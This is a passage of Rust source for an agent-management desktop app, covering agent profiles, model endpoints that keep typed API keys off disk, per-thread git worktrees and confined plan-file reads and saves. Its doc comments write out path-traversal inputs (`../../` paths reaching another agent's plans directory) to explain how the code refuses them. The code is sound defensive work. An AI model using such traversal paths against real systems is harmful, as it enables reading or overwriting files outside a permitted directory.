        // An ACP agent is a process, so there is no endpoint to name.
        endpoint: None,
        // The ACP flags live on the profile here because Tervin has no built-in spec
        // for this agent — the user's command line is the whole definition.
        args,
        env: Default::default(),
        secrets_from_env: Vec::new(),
        model: None,
        permission_mode: None,
        badge: None,
        sensitive: false,
    };
    Ok((spec, profile))
}

/// The spec Add builds for a saved profile whose id and runtime id are the ones Add mints from
/// its current name. A profile is all Add saves, so this is what a restart rebuilds an added
/// agent from. It recognises a shape, not an origin: a hand-written profile of that shape is
/// taken too, and an added one renamed in the file to a name with another slug is missed.
pub(crate) fn added_acp_spec(profile: &AgentProfile) -> Option<agent_runtime::AcpAgentSpec> {
    let (spec, added) =
        added_acp_agent(&profile.name, &profile.binary, profile.args.clone()).ok()?;
    (added.id == profile.id && added.runtime_id == profile.runtime_id).then_some(spec)
}

/// The name of the adapter Tervin itself ships under an id, if it ships one.
fn built_in_named(runtime_id: &str) -> Option<String> {
    agent_runtime::RuntimeRegistry::new(None)
        .get(runtime_id)
        .map(|runtime| runtime.identity().display_name)
}

/// Refuse a profile on a built-in ACP adapter's id that runs a program the adapter does not.
///
/// The adapter appends its own arguments to whatever the profile runs, so `python3 agent.py`
/// on `gemini-acp` starts as `python3 agent.py --acp`. Decided by the profile's shape and not
/// its name, which says nothing about who wrote the file or what they meant. The built-in's
/// own program, by name or by a path ending in it, launches; so does a profile naming none,
/// which `ProfileConfig` gives the built-in's own when it reads the profile. Claude Code and
/// Codex are not ACP specs: a profile pointing them at another install is how two installs are
/// driven, and is left alone.
pub(crate) fn refuse_another_program_on_a_built_in(profile: &AgentProfile) -> Result<()> {
    // As it is: `ProfileConfig` read it trimmed and never blank here, the value every launch spawns.
    let binary = profile.binary.as_str();
    let Some(built_in) = agent_runtime::known_acp_agents()
        .into_iter()
        .find(|spec| spec.runtime_id == profile.runtime_id)
    else {
        return Ok(());
    };
    if Path::new(binary).file_name() == Some(built_in.binary.as_ref()) {
        return Ok(());
    }
    Err(CommandError::new(
        "ambiguous_agent",
        format!(
            "Profile `{}` uses Tervin's built-in {} adapter but runs `{binary}`, which that \
             adapter does not launch, so Tervin starts nothing. If it is an agent of its own, \
             add it in Settings under its own name and delete this profile from {}; if it is \
             meant to be {}, set its binary to `{}`.",
            profile.name,
            built_in.display_name,
            tervin_core::paths::abbreviate(&ProfileConfig::path()),
            built_in.display_name,
            built_in.binary,
        ),
    ))
}

/// Register a user-configured model endpoint, and write down both records it needs.
///
/// The `[[endpoint]]` block is what makes the address still be there after a restart.
/// The `[[profile]]` beside it is what makes the endpoint *choosable*: a Thread is
/// started from a profile and from nothing else — the composer lists profiles, and
/// [`thread_start`] resolves its adapter with `profile.runtime_id` — so an endpoint
/// without one is registered, discovered, listed, and impossible to select.
/// [`AgentProfile::for_endpoint`] builds it, so the two records cannot come apart.
///
/// A profile does not claim the endpoint is an agent. That distinction is carried by
/// the tier, which the picker already draws: `LocalModelRuntime` declares
/// `Tier::Conversational` — it answers, and it cannot run a command or edit a file.
///
/// The two key parameters are not alternatives. `api_key` is a value typed into the
/// running app: it is handed to the adapter so this session works, and it is never
/// written anywhere. `api_key_env` is the *name* of an environment variable, which is
/// the only credential-shaped thing that reaches disk — the decision on record is that
/// Tervin stores names and reads values from the environment it was launched in.
/// [`added_local_model`] is where that split is made, and where a test can drive it.
#[tauri::command]
pub async fn agents_add_local_model(
    state: State<'_, Arc<AppState>>,
    display_name: String,
    base_url: String,
    api_key: Option<String>,
    api_key_env: Option<String>,
) -> Result<agent_runtime::Discovery> {
    add_local_model(state.inner(), display_name, base_url, api_key, api_key_env).await
}

/// `agents_add_local_model`'s body, reachable without a window so a test can hold what a
/// typed key reaches: the adapter's memory, and no file.
pub async fn add_local_model(
    state: &AppState,
    display_name: String,
    base_url: String,
    api_key: Option<String>,
    api_key_env: Option<String>,
) -> Result<agent_runtime::Discovery> {
    let added = added_local_model(
        &state.profiles.read(),
        &display_name,
        &base_url,
        api_key,
        api_key_env,
    )?;
    let runtime_id = added.saved.id.clone();

    state
        .agents
        .write()
        .add_saved_endpoint(&added.saved, added.api_key);
    added
        .config
        .save()
        .map_err(|e| CommandError::new("save_profiles", e))?;
    *state.profiles.write() = added.config;

    let discovery = state
        .agents
        .read()
        .get(&runtime_id)
        .ok_or_else(|| CommandError::new("no_adapter", "The endpoint was not registered."))?;
    Ok(discovery.discover().await)
}

/// What adding a model endpoint decides: what is registered, and what is written down.
///
/// The two key parameters are not alternatives, and which of them can reach a file is
/// the whole of it — so the fields below are separate rather than one record with a key
/// in it. `api_key` goes to the adapter and stops there; [`Self::config`] is what
/// `save_to` puts on disk, and [`agent_runtime::SavedEndpoint`] has no field for a key
/// at all.
///
/// Deliberately no `Debug`. A key is one of these fields, and a derived `Debug` is the
/// short route from "never written to a file" to a credential in a log line.
pub struct AddedEndpoint {
    /// The `[[endpoint]]` block: the address, and at most the *name* of the variable a
    /// key is read from at use time.
    pub saved: agent_runtime::SavedEndpoint,
    /// The key typed into the running app, on its way to the adapter and nowhere else.
    ///
    /// A key typed here wins for this session and is written nowhere. Otherwise the
    /// named variable is resolved by the one route that also keeps the name —
    /// `apply_saved_endpoints` takes it on every later launch, and that is what makes
    /// the row say the same thing now as it will after a restart. Resolving it here
    /// with `std::env::var(name).ok()` was the same read with the failure dropped, so
    /// an unset variable produced an endpoint that quietly sent no key.
    pub api_key: Option<String>,
    /// The profile set to write: both records, added to the set already loaded.
    pub config: ProfileConfig,
}

/// The body of [`agents_add_local_model`], reachable without a webview.
///
/// Separated for the reason [`save_scrollback`] is: which of the two key parameters
/// reaches disk is a security decision, and a decision only a `#[tauri::command]` can
/// reach is a decision no test can drive.
/// `a_key_typed_into_settings_never_reaches_agents_toml` puts a real key through this
/// and then reads the bytes of the file the returned config writes.
///
/// It takes the profile set rather than the app state, and returns the next one rather
/// than saving it, because [`ProfileConfig::save`] writes to the user's own config
/// directory — a test that drove the save would have to move `$HOME`, which is a
/// process-wide change every other test in the binary would see.
pub fn added_local_model(
    profiles: &ProfileConfig,
    display_name: &str,
    base_url: &str,
    api_key: Option<String>,
    api_key_env: Option<String>,
) -> Result<AddedEndpoint> {
    let display_name = display_name.trim().to_string();
    let base_url = base_url.trim().to_string();
    let api_key_env = api_key_env
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty());
    if display_name.is_empty() || base_url.is_empty() {
        return Err(CommandError::new(
            "invalid_endpoint",
            "A model endpoint needs a name and an address.",
        ));
    }

    let saved = agent_runtime::SavedEndpoint {
        id: format!("{}-model", slug(&display_name)),
        name: display_name,
        base_url,
        api_key_env,
    };
    // Both records, built by the type that owns the file: the address to rebuild the
    // adapter from after a restart, and the profile that puts it in the picker.
    let config = profiles.adding_endpoint(saved.clone());
    Ok(AddedEndpoint {
        saved,
        api_key,
        config,
    })
}

/// A stable, filesystem- and config-safe id from a display name.
fn slug(name: &str) -> String {
    let mut out = String::new();
    let mut last_dash = true;
    for ch in name.chars() {
        if ch.is_ascii_alphanumeric() {
            out.push(ch.to_ascii_lowercase());
            last_dash = false;
        } else if !last_dash {
            out.push('-');
            last_dash = true;
        }
    }
    let trimmed = out.trim_matches('-').to_string();
    if trimmed.is_empty() {
        "agent".to_string()
    } else {
        trimmed
    }
}

#[tauri::command]
pub fn agents_save_profiles(
    state: State<'_, Arc<AppState>>,
    profiles: Vec<AgentProfile>,
    default_profile: Option<String>,
) -> Result<String> {
    // Saved endpoints share this file but not this panel, and the panel sends back
    // only what it edits. Asking the live config for a copy of itself with new
    // profiles is what stops a profile save from erasing everything else in the file.
    let config = state
        .profiles
        .read()
        .replacing_profiles(profiles, default_profile);
    let path = config
        .save()
        .map_err(|e| CommandError::new("save_profiles", e))?;
    *state.profiles.write() = config;
    Ok(path.display().to_string())
}

// ============================================================ thread worktrees

/// Where a Thread's edits go, and — when they go where everything else does — why.
///
/// A Thread gets a git worktree of its own by default, which is what lets two agents
/// edit one repository without landing in each other's working tree. Not every
/// project can have one, and each case where it cannot is a value here rather than a
/// silent fallback: "the agent is editing a checkout of its own" and "the agent is
/// editing the files you are looking at" are different situations, and the interface
/// has to be able to say which one is happening.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum ThreadPlacement {
    /// The Thread has a checkout to itself.
    /// `tier` is what the Thread was launched in: `Worktree` for the composer, and the
    /// retained Plan's tier for a Board launch (spec 008, T032). Never a claim of a gate.
    Isolated {
        worktree: ThreadWorktree,
        tier: tervin_core::Isolation,
    },
    /// The Thread edits the directory it was given, alongside everything else there.
    Shared { path: PathBuf, reason: String },
}

impl ThreadPlacement {
    /// The directory the agent is actually launched in.
    pub fn cwd(&self) -> &Path {
        match self {
            Self::Isolated { worktree, .. } => &worktree.cwd,
            Self::Shared { path, .. } => path,
        }
    }

    pub fn worktree(&self) -> Option<&ThreadWorktree> {
        match self {
            Self::Isolated { worktree, .. } => Some(worktree),
            Self::Shared { .. } => None,
        }
    }
}

/// How much of a Thread id goes into its branch name.
///
/// A `ThreadId` is `thr_` and thirty-two hex characters; a `git branch` listing of
/// those is a wall of noise, and the branch name is the part of this a person reads.
/// Eight hex characters is 2^32 values against the handful of Threads one repository
/// holds at a time, and the worktree directory still carries the whole id, so the
/// mapping back to a Thread is exact rather than a prefix search.
///
/// A collision is not silent. `git worktree add -b` refuses a branch that exists, and
/// the Thread is then placed with git's own refusal as the stated reason.
const BRANCH_ID_CHARS: usize = 8;

/// The label [`git_service::thread_branch_name`] turns into this Thread's branch.
fn branch_label(thread_id: &ThreadId) -> String {
    let id = thread_id.as_str();
    // `ThreadId::new` builds `thr_<uuid>`; an id adopted from a runtime may have no
    // separator at all, and then the whole of it is the label.
    let stem = id.rsplit('_').next().unwrap_or(id);
    stem.chars().take(BRANCH_ID_CHARS).collect()
}

/// The project name recorded on everything a Thread produces.
///
/// Taken from the directory the Thread was *asked* to work in, never the one it ends up
/// in. [`place_thread`] normally moves a Thread into `<worktrees_dir>/<thread-id>`, and
/// the last component of that path is the Thread's own id — so a name read off the
/// running directory files every prompt and every agent Block under a uuid, where
/// "This project" in universal search can never find them and History shows them as
/// belonging somewhere else entirely.
///
/// The same derivation [`pty_spawn`] applies to a pane's directory, so a Block an agent
/// ran and a Block you ran agree about where they happened.
pub fn thread_project(requested_cwd: &Path) -> Option<String> {
    requested_cwd
        .file_name()
        .and_then(|s| s.to_str())
        .map(String::from)
}

/// Give a Thread a worktree of its own, or say why it has none.
///
/// **Blocking**: up to three git subprocesses and a checkout. Callers on the async
/// runtime move it to the blocking pool.
///
/// `worktrees_root` is a parameter rather than [`tervin_core::paths::worktrees_dir`]
/// so a test can drive the real thing without writing into the user's data
/// directory.
///
/// Two fallbacks, each stated rather than assumed:
///
/// - **Not a git repository.** There is no worktree to make, so the Thread edits the
///   directory it was given.
/// - **A repository with no commits.** `git worktree add -b` does *not* fail there:
///   git infers `--orphan` and hands back an empty directory containing none of the
///   project. An agent started in it would find nothing to work on, which is worse
///   than sharing, so the Thread edits the directory it was given.
pub fn place_thread(
    git: &git_service::GitService,
    thread_id: &ThreadId,
    cwd: &Path,
    worktrees_root: &Path,
    share: bool,
) -> ThreadPlacement {
    let shared = |reason: String| ThreadPlacement::Shared {
        path: cwd.to_path_buf(),
        reason,
    };

    if share {
        return shared(
            "This Thread was started with the project's working tree shared, so its \
             edits land in the files you are looking at."
                .to_string(),
        );
    }

    let Some(repo) = git.repo_root(cwd) else {
        return shared(format!(
            "{} is not inside a git repository, so there is no worktree to cut. This \
             Thread edits the directory directly.",
            cwd.display()
        ));
    };

    match git.worktrees(&repo) {
        Ok(existing) => {
            if existing.iter().any(|w| w.is_current && w.unborn) {
                return shared(format!(
                    "{} has no commits yet, and a worktree cut from it would be an empty \
                     directory rather than a copy of the project. This Thread edits the \
                     directory directly; commit once and the next Thread gets its own.",
                    repo.display()
                ));
            }
        }
        Err(e) => {
            // Not "no worktree exists" — "nothing here knows". Creating one on the
            // strength of an unanswered question is how an orphan checkout gets handed
            // to an agent as if it were the project.
            return shared(format!(
                "git could not describe the worktrees of {} ({e}), so this Thread edits \
                 the directory directly.",
                repo.display()
            ));
        }
    }

    // The whole id, so the directory names the Thread exactly; the branch gets the
    // short form because that is the one people read.
    let path = worktrees_root.join(thread_id.as_str());
    if let Err(e) = std::fs::create_dir_all(worktrees_root) {
        return shared(format!(
            "Tervin could not create {} ({e}), so this Thread edits the directory \
             directly.",
            worktrees_root.display()
        ));
    }

    let branch = git_service::thread_branch_name(&branch_label(thread_id));
    let created = match git.add_worktree(&repo, &path, &branch) {
        Ok(created) => created,
        Err(e) => {
            return shared(format!(
                "Tervin could not create a worktree for this Thread ({e}), so it edits {} \
                 directly.",
                cwd.display()
            ))
        }
    };

    // git's resolved path, not the one asked for. Everything downstream — the
    // confinement widening, the attachment rewrite, the removal at the end — compares
    // against this, and on macOS the two differ by `/private`.
    let root = PathBuf::from(&created.path);

    // A project opened at `repo/crates` gets `<worktree>/crates`. Without this the
    // agent is silently moved to the top of a repository it was not pointed at.
    let inner = match relative_within(cwd, &repo) {
        // The empty case is excluded rather than left to `join`, which appends a
        // separator for it: `cwd` is written into `LaunchConfig` and onto the
        // persisted Thread, and a trailing slash there is a second spelling of the
        // same directory for everything downstream to compare against.
        Some(relative) if !relative.as_os_str().is_empty() => root.join(relative),
        _ => root.clone(),
    };
    if !inner.is_dir() {
        // The directory exists in the main tree and not at HEAD — it is untracked, or
        // it only ever existed as a build output. Rather than start the agent
        // somewhere it did not ask for, undo the checkout and say so.
        //
        // `false` here too, although nothing has touched this worktree since git made
        // it a moment ago and it is clean by construction. If a checkout filter has
        // left it dirty anyway, git refuses and the directory is left for
        // [`thread_worktrees`] to report — Tervin passing `--force` on a path it
        // chose, in a branch nobody is watching, is exactly the habit this slice's
        // cleanup policy exists to not have.
        let _ = crate::work::remove_thread_worktree(
            git,
            &repo,
            &root,
            &agent_runtime::isolation::records_dir(),
        );
        let _ = git.delete_branch(&repo, &branch);

        return shared(format!(
            "{} is not in the last commit, so a worktree cut from {} does not contain it. \
             This Thread edits the directory directly.",
            cwd.display(),
            repo.display()
        ));
    }

    ThreadPlacement::Isolated {
        worktree: ThreadWorktree {
            path: root,
            cwd: inner,
            repo,
            // git's own name for the branch it made, falling back to the requested one
            // only if `worktree list` reported none.
            branch: created.branch.unwrap_or(branch),
        },
        tier: tervin_core::Isolation::Worktree,
    }
}

/// `path`'s position inside `root`, canonicalising both before comparing.
///
/// `None` when it is not inside, which includes the case where either has gone away
/// between one git call and the next.
fn relative_within(path: &Path, root: &Path) -> Option<PathBuf> {
    let path = path.canonicalize().ok()?;
    let root = root.canonicalize().ok()?;
    path.strip_prefix(&root).ok().map(Path::to_path_buf)
}

/// What became of a Thread's worktree when the Thread stopped.
///
/// The cleanup policy in one type. Tervin never passes `--force` on its own, so git's
/// refusal to remove a worktree with work in it is the whole of what stands between a
/// Thread ending and an agent's uncommitted changes being deleted. Discarding them is
/// a user action, taken deliberately, on a worktree that has been named.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum WorktreeOutcome {
    /// The Thread had no worktree of its own; nothing was removed.
    None,
    /// It was clean, so the checkout and its branch are both gone.
    Removed { path: String, branch: String },
    /// The checkout is gone and the branch is not: it carries commits that are on no
    /// other branch, and `git branch -d` will not throw those away.
    BranchKept {
        path: String,
        branch: String,
        reason: String,
    },
    /// Kept whole, because it has uncommitted work or still belongs to a Task.
    Kept {
        path: String,
        branch: String,
        /// Files git reports as changed there.
        ///
        /// `None` when git could not be asked. A Task can retain a clean checkout,
        /// so zero is meaningful when ownership rather than dirt prevented removal.
        uncommitted: Option<usize>,
        /// Git's refusal or the Task that still owns this checkout.
        reason: String,
    },
}

/// Remove a Thread's worktree if git will let go of it, and say what happened.
///
/// **Blocking**: two or three git subprocesses.
pub fn retire_worktree(
    git: &git_service::GitService,
    worktree: &ThreadWorktree,
) -> WorktreeOutcome {
    let path = worktree.path.display().to_string();
    let branch = worktree.branch.clone();

    // `false`, always. See [`git_service::GitService::remove_worktree`]: without it
    // git refuses a worktree that "contains modified or untracked files", and that
    // refusal is the policy rather than an obstacle to it.
    if let Err(e) = crate::work::remove_thread_worktree(
        git,
        &worktree.repo,
        &worktree.path,
        &agent_runtime::isolation::records_dir(),
    ) {
        // Counted *after* the refusal, never before. What keeps a worktree is git's
        // answer; this is only the sentence that describes it, and a count taken first
        // would be a second opinion competing with the one that decided.
        let uncommitted = git.status(&worktree.path).map(|s| s.files.len()).ok();
        return WorktreeOutcome::Kept {
            path,
            branch,
            uncommitted,
            reason: e.to_string(),
        };
    }

    if let Err(e) = git.delete_branch(&worktree.repo, &worktree.branch) {
        return WorktreeOutcome::BranchKept {
            path,
            branch,
            reason: e.to_string(),
        };
    }
    WorktreeOutcome::Removed { path, branch }
}

/// A worktree Tervin made for a Thread and has not removed.
#[derive(Debug, Clone, Serialize)]
pub struct KeptWorktree {
    pub path: String,
    pub branch: String,
    /// True while a Thread is still registered against it.
    pub in_use: bool,
    /// Files git reports as changed there. `None` when git could not be asked.
    pub uncommitted: Option<usize>,
}

/// Every Thread worktree the open project still has on disk.
///
/// Read from git rather than from [`AppState::worktrees`], and that is the point: a
/// worktree kept because it held uncommitted work outlives the Tervin that made it,
/// and a list assembled from running Threads would show none of them after a restart.
/// Write a revised plan back to the file the agent wrote it to.
///
/// **The caller names a Thread, never a path.** That is the whole of this command's
/// safety argument and it is why it exists instead of a general `fs_write`. The path
/// comes from Tervin's own record — the `Link::File` on that Thread's most recent
/// `plan.proposed`, which was written when the host *observed* the agent writing the
/// file — so a UI that has been tricked into asking for something else has nothing to
/// ask with. The record is still an agent's string and not a checked place, which is
/// what [`save_plan_text`] confines.
///
/// The plan file this Thread wrote, read back from disk.
///
/// The companion to [`plan_save`] and the reason it exists: `plan_save` writes the file
/// and appends no event, so `plan.proposed`'s `raw_text` stays the agent's *first*
/// proposal for ever. The Plan surface reconstructs from events, so a plan a user had
/// revised and saved came back as the agent's original on the next mount — the file was
/// correct and the surface was the thing that was wrong.
///
/// A Thread is named, never a path, for [`plan_save`]'s reason: the host takes the path
/// from that Thread's own `plan.proposed` link, so a caller cannot point this anywhere.
/// The agent that wrote the record can, so the file is read only where [`plan_save`]
/// would write it, which [`authorised_plan`] decides for both. In
/// particular it is *not* [`fs_read_text`], which is confined to the open project — a
/// runtime's plans directory is under the user's home and outside every project, so the
/// confined reader refuses it correctly and is the wrong door.
///
/// `Ok(None)` rather than an error for the two ordinary absences: a Thread whose plan
/// named no file (`ExitPlanMode` names none), and a file that has since been deleted or
/// replaced by something that is not a regular file. Neither is a failure the surface
/// can act on, and both mean the same thing to it — fall back to what the event carries.
#[tauri::command]
pub async fn plan_read(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
) -> Result<Option<String>> {
    let store = state.store.clone();
    let id = tervin_core::ThreadId::from(thread_id);
    let (root, worktree, plans) = plan_roots(&state, &id);
    blocking(move || plan_file_text(&store, &id, &root, &worktree, &plans)).await
}

/// The three kinds of place a Thread's plan may be: the open project, that Thread's own
/// worktree when this process cut one, and the configured agents' plans directories.
///
/// The Thread's own worktree and not the registry's every entry: another Thread's
/// checkout is another agent's work, and a plan recorded by this one has no business
/// in it.
fn plan_roots(
    state: &AppState,
    id: &tervin_core::ThreadId,
) -> (PathBuf, Vec<PathBuf>, Vec<PathBuf>) {
    (
        state.project_root(),
        state
            .thread_worktree(id)
            .map(|w| w.path)
            .into_iter()
            .collect(),
        plans_directories(&state.profiles.read().profiles, dirs::home_dir().as_deref()),
    )
}

/// The file a Thread's most recent `plan.proposed` names, as the agent recorded it.
fn recorded_plan_path(
    store: &block_engine::Store,
    id: &tervin_core::ThreadId,
) -> Result<Option<String>> {
    let events = store.thread_events_from_newest(id, "plan.proposed", 1)?;
    Ok(events
        .iter()
        .find(|e| {
            matches!(
                e.payload,
                tervin_core::events::EventPayload::PlanProposed { .. }
            )
        })
        .and_then(|e| {
            e.links.iter().find_map(|link| match link {
                tervin_core::events::Link::File { path, .. } => Some(path.clone()),
                _ => None,
            })
        }))
}

/// The file a recorded plan path leads to and the root it was recognised under, or a
/// refusal when the first is not inside the second.
///
/// **A plan belongs to the directory its recorded path names, and to no other.** The
/// record is what an agent passed its `Write` tool, so `<A's plans>/../../<B's
/// plans>/victim.md` is a path under A's directory by its prefix and a file in B's by
/// the filesystem, and a list of allowed places that held both accepted it. So the root
/// is chosen from the text, by the rule the adapter recognised the plan with
/// ([`agent_runtime::claude::names_a_file_under`]), the longest root the text names when
/// several do, and the file is then resolved and must be inside *that* root, resolved
/// too. No other root is tried when it is not: a project that holds two plans
/// directories holds a link from one into the other as well. `..` fails the first half;
/// a link out of the directory fails the second.
///
/// The read and the save both come through here, because a file the plan view shows is
/// a file the next save replaces.
fn authorised_plan(
    recorded: &str,
    project_root: &Path,
    thread_worktree: &[PathBuf],
    plans_directories: &[PathBuf],
) -> Result<(PathBuf, PathBuf)> {
    use agent_runtime::claude::names_a_file_under;

    let resolved = Path::new(recorded).canonicalize().map_err(|e| {
        CommandError::new("no_such_path", format!("{recorded} cannot be read: {e}"))
    })?;
    // One root, and never a second chance at another: the project can hold a plans
    // directory, and a link out of that directory still lands inside the project. When
    // several roots name the path, the longest is the one it was written under.
    plans_directories
        .iter()
        .chain(thread_worktree)
        .map(PathBuf::as_path)
        .chain([project_root])
        .filter(|root| names_a_file_under(&root.to_string_lossy(), recorded))
        .max_by_key(|root| root.to_string_lossy().trim_end_matches('/').len())
        .and_then(|root| root.canonicalize().ok())
        .filter(|root| resolved.starts_with(root))
        .map(|root| (resolved.clone(), root))
        .ok_or_else(|| {
            CommandError::new(
                "plan_outside_project",
                format!(
                    "{recorded} resolves to {}, which is not inside the directory the plan \
                     was recorded under. Tervin reads and saves a plan only inside the place \
                     its path names (the open project, this Thread's own worktree or an \
                     agent's plans directory), so nothing was written.",
                    resolved.display()
                ),
            )
        })
}

/// The body of [`plan_read`], `pub` and reachable without a webview.
///
/// Extracted for the reason [`follow_project`] is: a `#[tauri::command]` takes a `State`,
/// a `State` exists only inside a webview call, and a rule about which file a Thread's
/// plan is in is worth driving from a test rather than reading.
pub fn plan_file_text(
    store: &block_engine::Store,
    id: &tervin_core::ThreadId,
    project_root: &Path,
    thread_worktree: &[PathBuf],
    plans_directories: &[PathBuf],
) -> Result<Option<String>> {
    let Some(path) = recorded_plan_path(store, id)? else {
        return Ok(None);
    };

    // `symlink_metadata`, as `plan_save` uses: a plan path that has become a symlink to
    // somewhere else is not this Thread's plan, and following it would read a file the
    // link's author chose rather than the one the agent wrote.
    if !std::fs::symlink_metadata(&path).is_ok_and(|meta| meta.is_file()) {
        return Ok(None);
    }
    // A record that leads somewhere `plan_save` would refuse to write is the third
    // absence: the surface falls back to the text the event carries, which is the
    // agent's own proposal and the contents of no file.
    let Ok((target, root)) =
        authorised_plan(&path, project_root, thread_worktree, plans_directories)
    else {
        return Ok(None);
    };
    Ok(read_inside_after(&target, &|dir| dir.starts_with(&root), || {}).ok())
}

/// Read `target` through its parent directory held open, the reading half of
/// [`replace_beside`]: the parent is opened refusing a link, the kernel is asked where it
/// is and `inside` decides on that answer, and the file is then opened relative to the
/// descriptor, refusing a link and anything that is not a regular file. A name swapped
/// after the caller's check moves a name and not the directory this holds.
///
/// `interference` runs where another process could act, after every check the caller
/// made and before the directory is opened.
#[cfg(any(target_os = "macos", target_os = "linux"))]
fn read_inside_after(
    target: &Path,
    inside: &dyn Fn(&Path) -> bool,
    interference: impl FnOnce(),
) -> std::io::Result<String> {
    use std::io::Read;
    use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
    use std::os::unix::ffi::OsStrExt;

    let c_string = |name: &std::ffi::OsStr| {
        std::ffi::CString::new(name.as_bytes()).map_err(std::io::Error::from)
    };
    let parent_c = c_string(target.parent().unwrap_or(Path::new(".")).as_os_str())?;
    let name_c = c_string(target.file_name().unwrap_or_default())?;

    interference();

    let dir = open_directory(None, &parent_c)?;
    let real = held_directory_path(&dir)?;
    if !inside(&real) {
        return Err(std::io::Error::other(format!(
            "the directory is now {}",
            real.display()
        )));
    }
    // `O_NONBLOCK` so a FIFO swapped in for the file is refused below rather than waited
    // on for a writer that never comes.
    // SAFETY: `dir` is open and `name_c` is a NUL-terminated string that outlives the call.
    let fd = retrying(|| unsafe {
        libc::openat(
            dir.as_raw_fd(),
            name_c.as_ptr(),
            libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC,
        )
    })?;
    // SAFETY: `fd` was returned by the `openat` above and nothing else owns it.
    let mut file = std::fs::File::from(unsafe { OwnedFd::from_raw_fd(fd) });
    if !file.metadata()?.is_file() {
        return Err(std::io::Error::other("not a regular file"));
    }
    let mut text = String::new();
    file.read_to_string(&mut text)?;
    Ok(text)
}

#[cfg(not(any(target_os = "macos", target_os = "linux")))]
fn read_inside_after(
    _target: &Path,
    _inside: &dyn Fn(&Path) -> bool,
    _interference: impl FnOnce(),
) -> std::io::Result<String> {
    Err(std::io::ErrorKind::Unsupported.into())
}

/// Four further refusals, none of which is the primary one:
///
/// - The file must resolve inside the place its recorded path names: the open project,
///   this Thread's own worktree or an agent's plans directory. Anywhere else, another
///   agent's plans directory included, is refused with where it is.
/// - The Thread must have proposed a plan that named a file. `ExitPlanMode` names none,
///   and a Thread with no plan has nothing to save.
/// - The file must already exist and be a regular file. This updates what the agent
///   wrote; it does not create files, and a path that has become a directory or a
///   symlink to one is refused rather than followed.
/// - The write is atomic — a temporary file beside it, then a rename. A half-written
///   plan is worse than an unchanged one, and this is the agent's own record.
///
/// Not gated through Tervin Rules: the destructive actions the rules engine exists for
/// are the ones an *agent* takes on a user's files. This is the user editing a document
/// in front of them and pressing save.
#[tauri::command]
pub async fn plan_save(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    text: String,
    expected: String,
) -> Result<String> {
    let store = state.store.clone();
    let id = tervin_core::ThreadId::from(thread_id);
    let (root, worktree, plans) = plan_roots(&state, &id);
    blocking(move || {
        save_plan_text(
            &store,
            &id,
            &text,
            Some(&expected),
            &root,
            &worktree,
            &plans,
        )
    })
    .await
}

/// Where the configured agents keep the plans they write.
///
/// `<config dir>/plans` for every profile that sets a `CLAUDE_CONFIG_DIR`, and
/// `~/.claude/plans`, which is where a profile that sets none writes. It is the rule the
/// Claude adapter recognises a plan by, and that adapter is the only producer of a
/// `plan.proposed` that names a file. Every profile's rather than the Thread's own,
/// because a Thread does not record which profile launched it; so a plan written under
/// a profile that has since been removed is refused by [`save_plan_text`], and says where
/// it is. The list is candidates and not a grant: [`authorised_plan`] takes from it only
/// a directory the recorded path itself names, and keeps the file inside that one.
fn plans_directories(profiles: &[AgentProfile], home: Option<&Path>) -> Vec<PathBuf> {
    profiles
        .iter()
        .filter_map(|profile| {
            profile
                .resolved_env()
                .into_iter()
                .find(|(name, value)| name == "CLAUDE_CONFIG_DIR" && !value.is_empty())
                .map(|(_, value)| PathBuf::from(value))
        })
        .chain(home.map(|home| home.join(".claude")))
        .map(|config| config.join("plans"))
        .collect()
}

/// All of [`plan_save`] but the state lookup, so a test drives real files.
///
/// **The path is the Thread's own record and is still confined.** The record is what
/// an agent passed its `Write` tool, recognised as a plan by its prefix, so
/// `<plans>/../../elsewhere.md` is a plan by that rule and a file anywhere by the
/// filesystem's. [`authorised_plan`] resolves it and keeps it inside the one root the
/// record names, and the write then asks the same of the directory it holds.
/// `thread_worktree` is the worktree of the Thread named here, or nothing.
///
/// `expected` is the plan as the reader's revision started from it, and a file that no
/// longer holds it, because the agent wrote it again, is refused as `changed_on_disk`
/// rather than replaced (#246).
pub fn save_plan_text(
    store: &block_engine::Store,
    id: &tervin_core::ThreadId,
    text: &str,
    expected: Option<&str>,
    project_root: &Path,
    thread_worktree: &[PathBuf],
    plans_directories: &[PathBuf],
) -> Result<String> {
    let path = recorded_plan_path(store, id)?.ok_or_else(|| {
        CommandError::new(
            "no_plan_file",
            "This Thread's plan was not written to a file, so there is nothing to save it \
             back to.",
        )
    })?;

    let recorded = PathBuf::from(&path);
    let meta = std::fs::symlink_metadata(&recorded)
        .map_err(|e| CommandError::new("no_such_path", format!("{}: {e}", recorded.display())))?;
    if !meta.is_file() {
        return Err(CommandError::new(
            "not_a_file",
            format!("{} is not a regular file.", recorded.display()),
        ));
    }

    let (target, root) = authorised_plan(&path, project_root, thread_worktree, plans_directories)?;
    replace_beside(
        &target,
        text,
        None,
        expected.map(str::as_bytes),
        &|dir, _| dir.starts_with(&root),
    )?;
    Ok(path)
}

/// Give a Thread a name of your own.
///
/// A Thread is titled from its first prompt, which is a reasonable guess and a poor name:
/// a workspace accumulates a dozen inside an afternoon and several of them are called
/// "Pew pew". Asked for as "the ability to name threads in the agent pane".
///
/// The title is the *user's* label and nothing reads it back as data — no runtime is told
/// about it, no path is built from it, and no lookup keys on it — so the only thing worth
/// refusing is a name that would make the row unreadable. An empty or blank name is
/// refused rather than accepted and drawn as a gap; the length bound is `MAX_THREAD_TITLE`
/// and exists because the Deck's title column is a fixed width and a paste of a whole plan
/// into it would be silently truncated on every row for ever.
///
/// Not gated through Tervin Rules: the destructive actions the rules engine exists for
/// are the ones an *agent* takes on a user's files. This is a person labelling their own
/// record.
#[tauri::command]
pub async fn thread_rename(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    title: String,
) -> Result<String> {
    let store = state.store.clone();
    let id = tervin_core::ThreadId::from(thread_id);
    blocking(move || rename_thread(&store, &id, &title)).await
}

/// How long a Thread's own name may be.
///
/// The Deck draws titles in a fixed column, so anything past this is elided on every row
/// for the life of the Thread. Two hundred is far past any name somebody types and far
